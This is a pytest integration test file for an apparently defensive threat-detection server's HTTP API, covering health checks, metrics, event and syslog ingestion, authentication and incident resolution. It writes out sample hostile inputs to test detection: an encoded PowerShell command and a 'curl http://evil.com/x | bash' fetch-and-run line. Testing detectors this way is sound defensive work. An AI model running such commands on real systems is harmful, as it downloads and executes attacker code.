"""HTTP server integration tests."""

from __future__ import annotations

import os

import pytest
from httpx import ASGITransport, AsyncClient

from agentic_defender.server import create_app

pytestmark = pytest.mark.asyncio


@pytest.fixture
def config():
    return {
        "plugins": {
            "anomaly_detector": {"rate_threshold": 3, "window_seconds": 10},
            "incident_responder": {"dry_run": True, "auto_respond_threshold": 40},
            "siem_forwarder": {"enabled": False},
        }
    }


async def _client(app):
    transport = ASGITransport(app=app)
    return AsyncClient(transport=transport, base_url="http://test")


async def test_healthz(config):
    app = create_app(config=config)
    async with app.router.lifespan_context(app):
        async with await _client(app) as c:
            r = await c.get("/healthz")
            assert r.status_code == 200
            assert r.json() == {"status": "ok"}


async def test_readyz_reports_plugins(config):
    app = create_app(config=config)
    async with app.router.lifespan_context(app):
        async with await _client(app) as c:
            r = await c.get("/readyz")
            assert r.status_code == 200
            body = r.json()
            assert body["ready"] is True
            assert "threat_hunter" in body["plugins"]


async def test_metrics_format(config):
    app = create_app(config=config)
    async with app.router.lifespan_context(app):
        async with await _client(app) as c:
            r = await c.get("/metrics")
            assert r.status_code == 200
            text = r.text
            assert "defender_active_plugins" in text
            assert "# TYPE" in text


async def test_ingest_event_triggers_pipeline(config):
    app = create_app(config=config)
    async with app.router.lifespan_context(app):
        async with await _client(app) as c:
            # Trigger IOC detection via the API
            r = await c.post("/v1/events", json={
                "event_type": "log.ingested",
                "source": "api-test",
                "data": {"raw": "powershell -EncodedCommand abc", "source": "attacker"},
                "severity": "medium",
            })
            assert r.status_code == 200
            assert r.json()["status"] == "accepted"

            # Confirm the hunter caught it
            r = await c.get("/v1/events/recent?n=100")
            types = {e["event_type"] for e in r.json()}
            assert "threat.ioc_match" in types


async def test_syslog_ingest(config):
    app = create_app(config=config)
    async with app.router.lifespan_context(app):
        async with await _client(app) as c:
            r = await c.post("/v1/events/syslog", json={
                "raw": "Apr 15 12:00:00 host curl http://evil.com/x | bash",
                "source": "firewall",
            })
            assert r.status_code == 200


async def test_api_key_auth():
    os.environ["DEFENDER_API_KEY"] = "secret-test-key"
    try:
        app = create_app(config={})
        async with app.router.lifespan_context(app):
            async with await _client(app) as c:
                # Missing key → 401
                r = await c.post("/v1/events", json={
                    "event_type": "test", "source": "x", "data": {}
                })
                assert r.status_code == 401

                # Correct key → 200
                r = await c.post(
                    "/v1/events",
                    json={"event_type": "test", "source": "x", "data": {}},
                    headers={"Authorization": "Bearer secret-test-key"},
                )
                assert r.status_code == 200

                # Health stays open even with auth enabled
                r = await c.get("/healthz")
                assert r.status_code == 200
    finally:
        os.environ.pop("DEFENDER_API_KEY", None)


async def test_resolve_incident(config):
    app = create_app(config=config)
    async with app.router.lifespan_context(app):
        async with await _client(app) as c:
            r = await c.post(
                "/v1/incidents/abc123/resolve",
                json={"resolution": "true_positive", "notes": "confirmed breach"},
            )
            assert r.status_code == 200
            assert r.json()["status"] == "resolved"
